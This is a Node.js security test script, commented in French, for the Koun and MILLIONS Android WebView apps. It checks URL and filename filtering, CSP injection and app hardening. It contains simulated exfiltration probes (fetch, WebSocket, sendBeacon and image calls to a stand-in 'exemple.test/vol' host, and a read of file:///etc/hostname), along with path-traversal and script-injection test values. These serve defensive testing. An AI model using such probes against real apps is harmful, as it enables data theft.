// Contrôle de la sécurité des applications Koun et MILLIONS (propriétaire, 2026-12-05 : « Peux tu faire pour que personne ne puisse pirater
// l'application ni mon téléphone ») :
//   1. classe Garde (android/src/com/koun/app/Garde.java) sur la JVM : ressources refusées à la page, règles CSP placées dans la page, adresses que
//      le navigateur peut ouvrir, fichiers que le pont enregistre ;
//   2. les deux pages, avec les règles CSP que l'application leur ajoute (Garde.avecCsp), dans Chromium :
//      - rien n'est refusé à l'ouverture, ni pendant le champ « 5 derniers matchs » de MILLIONS (pont KounApp simulé, comme dans l'APK) ;
//      - le téléchargement par le pont de l'application (MainActivity.PONT_JS) passe : export JSON, et dans MILLIONS l'image du thème (bouton
//        « ⬇ IMAGE » de l'onglet ARCHIVE KOUN, PNG 1080 × 1350) et l'export des notes (fenêtre « ✎ NOTE », CARNET, fichier JSON) ;
//      - un script glissé dans la page ne joint pas internet (fetch, XMLHttpRequest, WebSocket, sendBeacon, image, script) ni les fichiers du
//        téléphone ; témoin : la même page sans les règles joint bien le serveur simulé ;
//   3. les pages ne contiennent rien que les règles refuseraient (eval, Worker, iframe, feuille ou image externe…) ;
//   4. MainActivity : réseau de la page bloqué, ressources interceptées, débogage fermé, caméra, micro et position refusés, pont restreint ;
//   5. manifeste et APK (aapt) : pas de sauvegarde automatique, pas de connexion en clair, pas de débogage, une seule activité, permissions
//      (Koun et Koun Simple : aucune ; MILLIONS : INTERNET seulement) ; la classe Garde et les règles CSP sont dans l'APK.
// Limite : pas d'Android ici ; la WebView réelle n'est pas lancée (Chromium de bureau pour les règles CSP, JVM pour Garde, aapt pour les APK).
// Usage : node outils/verifier_securite.js
const path = require('path'), fs = require('fs'), os = require('os'), { execFileSync } = require('child_process');
const { chromium } = require('playwright');
const R = path.join(__dirname, '..'), A = path.join(R, 'android');
const JAVA = fs.readFileSync(path.join(A, 'src/com/koun/app/MainActivity.java'), 'utf8');
const GARDE = path.join(A, 'src/com/koun/app/Garde.java');
const MAN = fs.readFileSync(path.join(A, 'AndroidManifest.xml'), 'utf8');
const CSP = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src blob: data:; base-uri 'none'; form-action 'none'";
const T = fs.mkdtempSync(path.join(os.tmpdir(), 'koun-securite-'));
let ecarts = 0; const veut = (quoi, a, b) => { const ok = JSON.stringify(a) === JSON.stringify(b); if (!ok) { ecarts++; console.log('  ✖ ' + quoi + ' : ' + JSON.stringify(a) + ' au lieu de ' + JSON.stringify(b)); } return ok; };

// ---------- 1. Garde sur la JVM (et les pages avec leurs règles CSP, écrites par Garde.avecCsp) ----------
const TEST = String.raw`package com.koun.app;

import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.Locale;

public class TestGarde {
    static int ecarts = 0;
    static void veut(String quoi, Object a, Object b) {
        if (a == null ? b != null : !a.equals(b)) { ecarts++; System.out.println("  ✖ " + quoi + " : " + a + " au lieu de " + b); }
    }
    static String fois(char c, int n) { return new String(new char[n]).replace('\0', c); }
    public static void main(String[] args) throws Exception {
        String[] permises = { "data:image/png;base64,iVBORw0KGgo=", "DATA:text/plain,x", "blob:file:///6f1c2d", "blob:null/6f1c2d", "about:blank",
            "content://com.android.providers.media.documents/document/image%3A12", "file:///android_asset/koun.bin", "file:///android_res/mipmap/ic_launcher.png" };
        for (String u : permises) veut("ressource permise : " + u, Garde.bloquee(u), false);
        String[] refusees = { null, "", "https://api.football-data.org/v4/teams/1", "http://example.com/x.png", "HTTPS://EXAMPLE.COM/", "wss://example.com/",
            "ws://10.0.0.1:8080/", "ftp://example.com/x", "file:///data/data/com.koun.millions/shared_prefs/koun.xml", "file:///sdcard/Download/scores.json",
            "file:///android_asset/../../data/x", "file:///android_asset/%2e%2e/%2E%2E/data/x", "file:///android_asset/a%2fb", "file:///android_asset/a\\b",
            "intent://x#Intent;end", "chrome://version", "javascript:alert(1)" };
        for (String u : refusees) veut("ressource refusée : " + u, Garde.bloquee(u), true);

        veut("règles CSP", Garde.CSP, args[0]);
        String M = Garde.META_CSP;
        veut("balise CSP", M, "<meta http-equiv=\"Content-Security-Policy\" content=\"" + args[0] + "\">");
        veut("CSP juste après <head>", Garde.avecCsp("<!DOCTYPE html><html lang=\"fr\"><head><meta charset=\"utf-8\"><script>x()</script></head><body></body></html>"),
            "<!DOCTYPE html><html lang=\"fr\"><head>" + M + "<meta charset=\"utf-8\"><script>x()</script></head><body></body></html>");
        veut("CSP après <HEAD …> (casse, attributs)", Garde.avecCsp("<HTML><HEAD lang=fr><TITLE>t</TITLE></HEAD>"), "<HTML><HEAD lang=fr>" + M + "<TITLE>t</TITLE></HEAD>");
        veut("<header> n'est pas <head> : CSP après le doctype", Garde.avecCsp("<!doctype html><header>h</header><script>x()</script>"),
            "<!doctype html>" + M + "<header>h</header><script>x()</script>");
        veut("sans doctype ni <head> : CSP au début", Garde.avecCsp("<p>x</p>"), M + "<p>x</p>");
        veut("page absente", Garde.avecCsp(null), null);
        for (int i = 1; i + 1 < args.length; i += 2) {
            String page = new String(Files.readAllBytes(Paths.get(args[i])), StandardCharsets.UTF_8), avec = Garde.avecCsp(page), h = avec.toLowerCase(Locale.ROOT);
            int m = avec.indexOf(M), tete = h.indexOf("<head"), script = h.indexOf("<script");
            veut(Paths.get(args[i]).getFileName() + " : une seule balise CSP, dans <head>, avant le premier script, le reste de la page intact",
                Arrays.asList(m == avec.lastIndexOf(M), tete >= 0 && tete < m, m < script, avec.length() == page.length() + M.length(), avec.equals(page.substring(0, m) + M + page.substring(m))),
                Arrays.asList(true, true, true, true, true));
            Files.write(Paths.get(args[i + 1]), avec.getBytes(StandardCharsets.UTF_8));
        }

        String g = "https://www.google.com/search?hl=fr&q=Willem%20II%20vs%20Feyenoord";
        veut("navigateur : recherche Google", Garde.adresseNavigateur(g), true);
        veut("navigateur : inscription football-data.org", Garde.adresseNavigateur("https://www.football-data.org/client/register"), true);
        String[] non = { null, "", "http://www.google.com/search?q=x", "https://www.google.com.exemple.com/search?q=x", "https://www.google.com/url?q=https://exemple.com",
            "https://www.google.com/searchx?q=x", "https://www.google.com/search?q=a b", "https://www.google.com/search?q=é", "https://www.google.com/search?q=\"><script>",
            "https://www.google.com/search?q=a\\b", "https://exemple.com/", "https://football-data.org.exemple.com/", "intent://scan/#Intent;scheme=zxing;end",
            "javascript:alert(1)", "file:///android_asset/koun.bin", g + "&x=" + fois('a', 2000) };
        for (String u : non) veut("navigateur : adresse refusée : " + (u == null ? null : u.substring(0, Math.min(u.length(), 70))), Garde.adresseNavigateur(u), false);

        veut("fichier : export des scores", Garde.nomFichier("scores-saisis-2026-12-05.json"), "scores-saisis-2026-12-05.json");
        veut("fichier : thèmes", Garde.nomFichier("koun-themes.json"), "koun-themes.json");
        veut("fichier : collection de logos", Garde.nomFichier("logos-koun-2026-12-05.json"), "logos-koun-2026-12-05.json");
        veut("fichier : sans nom", Arrays.asList(Garde.nomFichier(null), Garde.nomFichier("")), Arrays.asList("koun.json", "koun.json"));
        veut("fichier : caractères remplacés", Garde.nomFichier("logos koun é.json"), "logos_koun__.json");
        String[] noms = { "virus.apk", "page.html", "scores.json.apk", "../../x.json", ".json", ".cache.json", "x.JSON.exe", fois('a', 120) + ".json" };
        for (String n : noms) veut("fichier refusé : " + n.substring(0, Math.min(n.length(), 40)), Garde.nomFichier(n), null);
        veut("data URL JSON", Garde.dataUrlAcceptee("data:application/json;base64,eyJhIjoxfQ=="), true);
        veut("data URL JSON avec charset", Garde.dataUrlAcceptee("data:application/json;charset=utf-8;base64,e30="), true);
        String[] du = { null, "", "data:application/json,{}", "https://exemple.com/x.json", "blob:file:///1", "data:;base64" };
        for (String d : du) veut("data URL refusée : " + d, Garde.dataUrlAcceptee(d), false);
        veut("taille maximale d'un téléchargement : 64 Mio de caractères", Garde.MAX_DATA_URL, 64 * 1024 * 1024);
        veut("JSON : objet", Garde.jsonPlausible("{\"a\":1}".getBytes(StandardCharsets.UTF_8)), true);
        veut("JSON : liste après des espaces", Garde.jsonPlausible(" \n\t[1]".getBytes(StandardCharsets.UTF_8)), true);
        veut("JSON : marque d'ordre UTF-8", Garde.jsonPlausible(new byte[]{(byte) 0xef, (byte) 0xbb, (byte) 0xbf, '{', '}'}), true);
        byte[][] pas = { null, new byte[0], "   ".getBytes(StandardCharsets.UTF_8), new byte[]{'P', 'K', 3, 4}, "<html><script>".getBytes(StandardCharsets.UTF_8),
            "MZ".getBytes(StandardCharsets.UTF_8), "\"texte\"".getBytes(StandardCharsets.UTF_8) };
        for (int i = 0; i < pas.length; i++) veut("pas du JSON (cas " + i + ")", Garde.jsonPlausible(pas[i]), false);

        // image du thème (onglet ARCHIVE de MILLIONS, 2026-12-11) : un nom en .png et une vraie image PNG ; rien d'autre sous ce nom
        veut("fichier : image du thème", Garde.nomFichier("koun-theme-2026-12-10-lyon-union-saint-gilloise-2-2.png"), "koun-theme-2026-12-10-lyon-union-saint-gilloise-2-2.png");
        veut("fichier : image, majuscules", Garde.nomFichier("THEME.PNG"), "THEME.PNG");
        String[] nomsImg = { "x.png.apk", "x.png.html", "page.svg", "image.jpg", ".png", ".x.png", "a.png", fois('a', 120) + ".png" };
        for (String n : nomsImg) veut("fichier refusé : " + n.substring(0, Math.min(n.length(), 40)), Garde.nomFichier(n), null);
        ByteArrayOutputStream png = new ByteArrayOutputStream();
        javax.imageio.ImageIO.write(new BufferedImage(3, 2, BufferedImage.TYPE_INT_RGB), "png", png);
        byte[] img = png.toByteArray(), json = "{\"a\":1}".getBytes(StandardCharsets.UTF_8), tronque = Arrays.copyOf(img, 20), faux = img.clone();
        faux[13] = 'X';
        veut("PNG : vraie image (ImageIO)", Garde.pngPlausible(img), true);
        byte[][] pasPng = { null, new byte[0], tronque, faux, json, new byte[]{'P', 'K', 3, 4}, "<html><script>".getBytes(StandardCharsets.UTF_8), "GIF89a".getBytes(StandardCharsets.UTF_8) };
        for (int i = 0; i < pasPng.length; i++) veut("pas une image PNG (cas " + i + ")", Garde.pngPlausible(pasPng[i]), false);
        veut("type : image PNG nommée .png", Garde.typeAccepte("theme.png", img), "image/png");
        veut("type : JSON nommé .json", Garde.typeAccepte("scores.json", json), "application/json");
        veut("type : JSON nommé .png refusé", Garde.typeAccepte("theme.png", json), null);
        veut("type : PNG nommée .json refusée", Garde.typeAccepte("scores.json", img), null);
        veut("type : application sous un nom .png refusée", Garde.typeAccepte("theme.png", new byte[]{'P', 'K', 3, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0}), null);
        veut("type : autre nom refusé", Arrays.asList(Garde.typeAccepte("page.html", json), Garde.typeAccepte(null, img), Garde.typeAccepte("theme.png", null)), Arrays.asList(null, null, null));

        System.out.println("GARDE JAVA : écarts : " + ecarts);
        System.exit(ecarts == 0 ? 0 : 1);
    }
}
`;
const PAGES = [['Koun', path.join(R, 'koun.html'), path.join(T, 'koun-csp.html')], ['MILLIONS', path.join(R, 'millions/1.html'), path.join(T, 'millions-csp.html')],
  ['Koun Simple', path.join(R, 'koun-simple.html'), path.join(T, 'koun-simple-csp.html')]];
function jvm() {
  fs.mkdirSync(path.join(T, 'src'), { recursive: true });
  fs.writeFileSync(path.join(T, 'src', 'TestGarde.java'), TEST);
  execFileSync('javac', ['-nowarn', '-XDsuppressNotes', '-encoding', 'UTF-8', '-d', path.join(T, 'classes'), GARDE, path.join(T, 'src', 'TestGarde.java')], { stdio: 'inherit' });
  const env = Object.assign({}, process.env); delete env.JAVA_TOOL_OPTIONS;
  try {
    process.stdout.write(execFileSync('java', ['-Dfile.encoding=UTF-8', '-Dstdout.encoding=UTF-8', '-cp', path.join(T, 'classes'), 'com.koun.app.TestGarde', CSP]
      .concat(...PAGES.map(p => [p[1], p[2]])), { env, encoding: 'utf8' }));
  } catch (e) { if (e.stdout) process.stdout.write(String(e.stdout)); ecarts++; console.log('  ✖ contrôle de Garde sur la JVM en échec'); }
}

// ---------- 2. les pages avec leurs règles CSP, dans Chromium ----------
const PONT_JS = ((/PONT_JS = ([\s\S]*?);\n/.exec(JAVA) || [])[1] || '').match(/"(?:[^"\\]|\\.)*"/g).map(x => JSON.parse(x)).join('');
const CLE = '0123456789abcdef0123456789abcdef';
const E = (id, name, shortName, tla) => ({ id, name, shortName, tla });
const WIL = E(676, 'Willem II Tilburg', 'Willem II', 'WIL'), FEY = E(675, 'Feyenoord Rotterdam', 'Feyenoord', 'FEY'), AJA = E(678, 'AFC Ajax', 'Ajax', 'AJA'),
  PSV = E(674, 'PSV', 'PSV', 'PSV'), EXC = E(670, 'SBV Excelsior', 'Excelsior', 'EXC');
const M = (utcDate, homeTeam, awayTeam, h, a) => ({ id: utcDate + homeTeam.id, utcDate, status: 'FINISHED', competition: { code: 'DED', name: 'Eredivisie' }, homeTeam, awayTeam,
  score: { winner: h > a ? 'HOME_TEAM' : h < a ? 'AWAY_TEAM' : 'DRAW', duration: 'REGULAR', fullTime: { home: h, away: a }, halfTime: { home: 0, away: 0 } } });
const MATCHS = { 676: [M('2026-11-22T15:45:00Z', PSV, WIL, 3, 0), M('2026-11-29T13:30:00Z', WIL, AJA, 2, 1)], 675: [M('2026-11-22T13:30:00Z', AJA, FEY, 2, 2), M('2026-11-30T15:45:00Z', FEY, EXC, 4, 0)] };
function api(url) {
  const p = new URL(url).pathname.replace(/^\/v4\//, ''); let m;
  if (p === 'competitions/DED/teams') return { code: 200, body: { count: 5, teams: [WIL, FEY, AJA, PSV, EXC] } };
  if ((m = /^teams\/(\d+)\/matches$/.exec(p)) && MATCHS[m[1]]) return { code: 200, body: { resultSet: { count: MATCHS[m[1]].length }, matches: MATCHS[m[1]] } };
  return { code: 404, body: { message: 'The resource you are looking for does not exist.', errorCode: 404 } };
}
// le pont de l'application, simulé : enregistrer (appelé par PONT_JS), ouvrirWeb, lireWeb (réponse par window.kounReponseWeb, comme MainActivity.repondre)
const PONT = 'window.KounApp = { enregistrer: function (d, n) { window.__enr.push([n, String(d)]); }, ouvrirWeb: function () {},'
  + ' lireWeb: function (id, url, cle) { window.__api(url, cle).then(function (s) { var r = JSON.parse(s);'
  + ' setTimeout(function () { window.kounReponseWeb(id, r.code, JSON.stringify(r.body)); }, 5); }); } };'
  + ' try { localStorage.setItem("millions_cle_fd", "' + CLE + '"); } catch (e) {}';
const ESPION = 'window.__csp = []; window.__enr = []; document.addEventListener("securitypolicyviolation", function (e) {'
  + ' window.__csp.push(e.effectiveDirective + " " + String(e.blockedURI || "").slice(0, 40)); }, true);';
const GIF = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');

// un script glissé dans la page essaie de joindre internet et les fichiers du téléphone
async function sondes(p) {
  return p.evaluate(async () => {
    const avant = window.__csp.length, r = {};
    r.fetch = await fetch('https://exemple.test/vol?d=1').then(x => 'lu ' + x.status, () => 'refusé');
    r.xhr = await new Promise(res => { try { const x = new XMLHttpRequest(); x.open('GET', 'https://exemple.test/vol?d=2'); x.onload = () => res('lu ' + x.status); x.onerror = () => res('refusé'); x.send(); } catch (e) { res('refusé'); } });
    r.websocket = await new Promise(res => { try { const w = new WebSocket('wss://exemple.test/vol'); w.onopen = () => res('ouvert'); w.onerror = () => res('refusé'); setTimeout(() => res('sans réponse'), 4000); } catch (e) { res('refusé'); } });
    try { navigator.sendBeacon('https://exemple.test/vol?d=3', 'x'); } catch (e) {}
    const img = src => new Promise(res => { const i = new Image(); i.onload = () => res('lu'); i.onerror = () => res('refusé'); i.src = src; });
    r.imageWeb = await img('https://exemple.test/vol.gif?d=4');
    r.imageFichier = await img('file:///etc/hostname');
    r.imageData = await img('data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7');
    r.script = await new Promise(res => { const s = document.createElement('script'); s.onload = () => res('lu'); s.onerror = () => res('refusé'); s.src = 'https://exemple.test/vol.js'; document.head.appendChild(s); });
    await new Promise(res => setTimeout(res, 400));
    r.refus = window.__csp.slice(avant).map(x => x.split(' ')[0]).sort();
    return r;
  });
}

(async () => {
  try {
    jvm();
    for (const [nom, , csp] of PAGES) if (!fs.existsSync(csp)) { ecarts++; console.log('  ✖ ' + nom + ' : page avec CSP non écrite par Garde.avecCsp'); }
    const b = await chromium.launch();
    for (const [nom, source, csp] of PAGES) {
      if (!fs.existsSync(csp)) continue;
      for (const avecRegles of [true, false]) {
        const ctx = await b.newContext({ viewport: { width: 390, height: 844 }, locale: 'fr-FR' }), reseau = [], erreurs = [];
        await ctx.route(/^https?:/, r => { const u = r.request().url(); reseau.push(u);
          const [type, corps] = /\.gif/.test(u) ? ['image/gif', GIF] : /\.js/.test(u) ? ['application/javascript', '/* témoin */'] : ['text/plain', 'volé'];
          return r.fulfill({ status: 200, contentType: type, body: corps, headers: { 'Access-Control-Allow-Origin': '*' } }); });
        await ctx.exposeFunction('__api', url => JSON.stringify(api(url)));
        await ctx.addInitScript(ESPION); await ctx.addInitScript(PONT);
        const p = await ctx.newPage(); p.on('pageerror', e => erreurs.push(e.message));
        await p.goto('file://' + (avecRegles ? csp : source), { waitUntil: 'load' });
        await p.waitForTimeout(1200);
        if (avecRegles) {
          veut(nom + ' avec CSP : rien de refusé à l’ouverture, aucune erreur', [await p.evaluate(() => window.__csp), erreurs], [[], []]);
          // téléchargement par le pont de l'application (comme l'export des scores saisis)
          await p.evaluate(PONT_JS);
          await p.evaluate(() => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob([JSON.stringify({ essai: 'é' }, null, 1)], { type: 'application/json' }));
            a.download = 'scores-saisis-essai.json'; document.body.appendChild(a); a.click(); a.remove(); });
          await p.waitForFunction(() => window.__enr.length > 0, null, { timeout: 5000 }).catch(() => {});
          const enr = await p.evaluate(() => window.__enr.map(([n, d]) => [n, d.slice(0, d.indexOf(',') + 1), new TextDecoder().decode(Uint8Array.from(atob(d.split(',')[1]), c => c.charCodeAt(0)))]));
          veut(nom + ' avec CSP : le téléchargement par le pont passe (lecture du blob)', enr, [['scores-saisis-essai.json', 'data:application/json;base64,', '{\n "essai": "é"\n}']]);
          if (nom === 'MILLIONS') { // l'image du thème (bouton « ⬇ IMAGE » de l'archive) passe par le même pont : une vraie image PNG, 1080 × 1350
            await p.evaluate(() => { if (!document.getElementById('archivePanel').classList.contains('open')) document.getElementById('archivesNav').click(); });
            await p.waitForFunction(() => window.KOUN_IMAGE && document.querySelector('#kaL [data-image]'), null, { timeout: 30000 });
            const att = await p.evaluate(() => { window.__enr.length = 0; const r = document.querySelector('#kaL .ka-ligne'), x = window.KOUN_ARC[0].m[0];
              r.querySelector('[data-image]').click(); return window.KOUN_IMAGE.nomFichier({ date: x[0], equipe1: x[2], equipe2: x[3], score: x[5] }); });
            await p.waitForFunction(() => window.__enr.length > 0, null, { timeout: 15000 }).catch(() => {});
            const img = await p.evaluate(() => window.__enr.map(([n, d]) => { const o = Uint8Array.from(atob(d.split(',')[1]), c => c.charCodeAt(0)), v = new DataView(o.buffer);
              return [n, d.slice(0, d.indexOf(',') + 1), [...o.slice(0, 8)].join(','), String.fromCharCode(...o.slice(12, 16)), v.getUint32(16), v.getUint32(20)]; }));
            veut('MILLIONS avec CSP : l’image du thème passe par le pont (PNG 1080 × 1350), rien de refusé', [img, await p.evaluate(() => window.__csp), erreurs],
              [[[att, 'data:image/png;base64,', '137,80,78,71,13,10,26,10', 'IHDR', 1080, 1350]], [], []]);
            await p.evaluate(() => document.getElementById('archiveClose').click());
          }
          if (nom === 'MILLIONS') { // les notes de la fenêtre « ✎ NOTE » (CARNET, ⬇ EXPORTER) passent par le même pont : un fichier JSON
            await p.waitForFunction(() => window.KOUN_NOTES && document.getElementById('notesNav'), null, { timeout: 30000 });
            await p.evaluate(() => { window.__enr.length = 0;
              KOUN_NOTES.fusionner(JSON.stringify([{ id: 'essaiPont1', cat: 'victoire', theme: [9, 4, 5, 15], e1: 'Lyon', e2: 'Union Saint-Gilloise', date: '2026-12-10', champ: 'Europa League', texte: 'note é', figures: [{ m: 9 }], tags: ['nul'], etoiles: 2 }]));
              document.getElementById('notesNav').click(); document.querySelector('#notesPanel [data-o="carnet"]').click(); document.querySelector('#notesPanel [data-act="exporter"]').click(); });
            await p.waitForFunction(() => window.__enr.length > 0, null, { timeout: 15000 }).catch(() => {});
            const nt = await p.evaluate(() => window.__enr.map(([n, d]) => { const j = JSON.parse(new TextDecoder().decode(Uint8Array.from(atob(d.split(',')[1]), c => c.charCodeAt(0))));
              return [/^notes-koun-\d{4}-\d{2}-\d{2}\.json$/.test(n), d.slice(0, d.indexOf(',') + 1), j.format, j.notes.map(x => [x.id, x.texte, x.figures])]; }));
            veut('MILLIONS avec CSP : les notes (✎ NOTE, ⬇ EXPORTER) passent par le pont (JSON), rien de refusé', [nt, await p.evaluate(() => window.__csp), erreurs],
              [[[true, 'data:application/json;base64,', 'notes-koun', [['essaiPont1', 'note é', [{ m: 9, f: 13 }]]]]], [], []]);
            await p.evaluate(() => KOUN_NOTES.fermer());
          }
          if (nom === 'MILLIONS') {
            await p.waitForFunction(() => typeof run === 'function' && window.kounEquipesWeb && document.getElementById('kewLigne'), null, { timeout: 30000 });
            await p.evaluate(() => { if (typeof setControlMode === 'function') setControlMode('4d'); }); await p.waitForTimeout(60);
            await p.fill('#infoHome', 'Willem II'); await p.fill('#infoAway', 'Feyenoord'); await p.fill('#infoCompetition', 'Eredivisie'); await p.dispatchEvent('#infoCompetition', 'input');
            await p.click('#kewLigne [data-kew="m"]');
            await p.waitForFunction(() => { const f = document.getElementById('kewForme'), c = document.getElementById('kewFormeCorps'); return f && !f.hidden && c.innerHTML && !c.querySelector('.kew-f-att'); }, null, { timeout: 15000 });
            const F = await p.evaluate(() => [...document.querySelectorAll('#kewForme .kew-eq')].map(e => [e.querySelector('.kew-eq-t b').textContent,
              [...e.querySelectorAll('.kew-pills .kew-r')].map(x => x.textContent).join('')]));
            veut('MILLIONS avec CSP : le champ « 5 derniers matchs » s’affiche par le pont, rien de refusé', [F, await p.evaluate(() => window.__csp), erreurs], [[['Willem II', 'VD'], ['Feyenoord', 'VN']], [], []]);
          }
          const s = await sondes(p);
          veut(nom + ' avec CSP : un script glissé dans la page ne joint ni internet ni les fichiers du téléphone',
            [s.fetch, s.xhr, s.websocket, s.imageWeb, s.imageFichier, s.script, s.imageData, reseau],
            ['refusé', 'refusé', 'refusé', 'refusé', 'refusé', 'refusé', 'lu', []]);
          veut(nom + ' avec CSP : refus notés par la page', s.refus, ['connect-src', 'connect-src', 'connect-src', 'connect-src', 'img-src', 'img-src', 'script-src-elem']);
        } else {
          const s = await sondes(p);
          veut(nom + ' sans CSP (témoin) : le même script joint le serveur simulé', [s.fetch, s.xhr, s.imageWeb, s.script, reseau.length >= 4], ['lu 200', 'lu 200', 'lu', 'lu', true]);
        }
        await ctx.close();
      }
    }
    await b.close();

    // ---------- 3. rien dans les pages que les règles refuseraient ----------
    for (const [nom, source] of PAGES) {
      const s = fs.readFileSync(source, 'utf8'), n = re => (s.match(re) || []).length;
      veut(nom + ' : ni eval, ni Function, ni Worker, ni iframe, ni WebSocket, ni feuille, police, image ou script externes',
        [n(/\beval\s*\(/g), n(/new\s+Function\s*\(/g), n(/setTimeout\(\s*["'`]|setInterval\(\s*["'`]/g), n(/new\s+(?:Shared)?Worker\s*\(/g), n(/<iframe|createElement\(\s*["']iframe/gi),
          n(/WebSocket|EventSource|sendBeacon/g), n(/<link\b/gi), n(/@import/g), n(/(?:src|href)\s*=\s*["']https?:/gi), n(/url\(\s*["']?https?:/gi)],
        [0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    }
    veut('MILLIONS : un seul fetch, celui du navigateur (le champ « 5 derniers matchs » passe par le pont dans l’APK)',
      (fs.readFileSync(path.join(R, 'millions/1.html'), 'utf8').match(/\bfetch\s*\(/g) || []).length, 1);

    // ---------- 4. MainActivity ----------
    veut('MainActivity : débogage fermé, réseau de la page bloqué, fichiers fermés, position refusée, pas de http dans https, ressources interceptées',
      [/WebView\.setWebContentsDebuggingEnabled\(false\);/, /r\.setBlockNetworkLoads\(true\);/, /r\.setAllowFileAccessFromFileURLs\(false\);/, /r\.setAllowUniversalAccessFromFileURLs\(false\);/,
        /r\.setGeolocationEnabled\(false\);/, /r\.setMixedContentMode\(WebSettings\.MIXED_CONTENT_NEVER_ALLOW\);/, /r\.setSaveFormData\(false\);/,
        /shouldInterceptRequest\(WebView v, WebResourceRequest demande\) \{\s*if \(!Garde\.bloquee\(String\.valueOf\(demande\.getUrl\(\)\)\)\) return null;\s*return new WebResourceResponse\("text\/plain", "UTF-8", 403,/]
        .map(re => re.test(JAVA)), [true, true, true, true, true, true, true, true]);
    veut('MainActivity : caméra, micro et position refusés ; page chargée avec ses règles CSP',
      [/public void onPermissionRequest\(PermissionRequest demande\) \{\s*demande\.deny\(\);/, /onGeolocationPermissionsShowPrompt\(String origine, GeolocationPermissions\.Callback rappel\) \{\s*rappel\.invoke\(origine, false, false\);/,
        /vue\.loadDataWithBaseURL\(BASE, Garde\.avecCsp\(Coffre\.ouvrir\(/].map(re => re.test(JAVA)), [true, true, true]);
    veut('MainActivity : un seul pont (KounApp), trois fonctions ; navigateur et fichiers filtrés par Garde',
      [(JAVA.match(/addJavascriptInterface\(/g) || []).length, [...JAVA.matchAll(/@JavascriptInterface\s+public void (\w+)/g)].map(m => m[1]),
        /if \(!Garde\.adresseNavigateur\(url\)\) return;/.test(JAVA), /String n = Garde\.nomFichier\(nom\)/.test(JAVA), /Garde\.dataUrlAcceptee\(dataUrl\)/.test(JAVA),
        /String type = Garde\.typeAccepte\(n, octets\);\s*if \(type == null\) throw/.test(JAVA), /cv\.put\("mime_type", type\);/.test(JAVA)],
      [1, ['ouvrirWeb', 'lireWeb', 'enregistrer'], true, true, true, true, true]);

    // ---------- 5. manifeste et APK ----------
    veut('manifeste : pas de sauvegarde, pas de connexion en clair, pas de débogage, ni permission, ni service, ni récepteur, ni fournisseur, une seule activité',
      [/android:allowBackup="false"/.test(MAN), /android:usesCleartextTraffic="false"/.test(MAN), /debuggable/.test(MAN), /<uses-permission/.test(MAN), /<(service|receiver|provider)\b/.test(MAN),
        (MAN.match(/<activity\b/g) || []).length], [true, true, false, false, false, 1]);
    let aapt = null; try { aapt = execFileSync('sh', ['-c', 'command -v aapt'], { encoding: 'utf8' }).trim(); } catch (e) {}
    if (!aapt) console.log('  (aapt absent : APK non contrôlés)');
    for (const [apk, perms] of [['koun.apk', []], ['millions.apk', ['android.permission.INTERNET']], ['koun-simple.apk', []]]) {
      const f = path.join(A, 'sortie', apk);
      if (!aapt || !fs.existsSync(f)) continue;
      const x = execFileSync(aapt, ['dump', 'xmltree', f, 'AndroidManifest.xml'], { encoding: 'utf8' });
      const bool = nom => { const m = new RegExp('A: android:' + nom + '\\(0x[0-9a-f]+\\)=\\(type 0x12\\)0x([0-9a-f]+)').exec(x); return m ? m[1] !== '0' : null; };
      const badging = execFileSync(aapt, ['dump', 'badging', f], { encoding: 'utf8' });
      const p = execFileSync(aapt, ['dump', 'permissions', f], { encoding: 'utf8' }).split('\n').filter(l => /uses-permission/.test(l)).map(l => (l.match(/'([^']+)'/) || [])[1]);
      const dex = execFileSync('unzip', ['-p', f, 'classes.dex'], { maxBuffer: 64 * 1024 * 1024 });
      veut(apk + ' : sauvegarde, connexion en clair, débogage, composants, permissions, Garde et règles CSP dans le code',
        [bool('allowBackup'), bool('usesCleartextTraffic'), /debuggable/.test(x) || /application-debuggable/.test(badging),
          ['activity', 'activity-alias', 'service', 'receiver', 'provider'].map(e => (x.match(new RegExp('E: ' + e + ' ', 'g')) || []).length), p,
          dex.includes(Buffer.from('Lcom/koun/app/Garde;')), dex.includes(Buffer.from(CSP))],
        [false, false, false, [1, 0, 0, 0, 0], perms, true, true]);
    }
  } catch (e) {
    ecarts++; console.log('  ✖ ' + (e && e.stack || e));
  } finally {
    fs.rmSync(T, { recursive: true, force: true });
  }
  console.log('SÉCURITÉ : écarts : ' + ecarts);
  process.exit(ecarts ? 1 : 0);
})();
